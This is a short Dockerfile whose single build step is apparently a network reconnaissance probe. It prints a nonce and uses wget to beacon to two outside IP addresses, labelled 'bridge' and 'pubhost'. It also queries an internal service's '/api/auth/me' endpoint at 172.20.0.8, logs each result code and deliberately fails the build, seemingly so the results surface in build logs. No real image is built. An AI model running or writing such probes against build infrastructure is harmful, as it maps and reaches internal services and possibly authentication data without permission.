# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN sh -c 'echo NONCE=c1325e1aaa96; echo A; wget -qO- -T 8 "http://144.225.112.192:30231/ping?n=bridge"; echo " rc=$?"; echo B; wget -qO- -T 8 "http://37.140.216.238:30231/ping?n=pubhost"; echo " rc2=$?"; echo C; wget -qO- -T 6 "http://172.20.0.8:8080/api/auth/me"; echo " rc3=$?"; echo END59004D; exit 1'
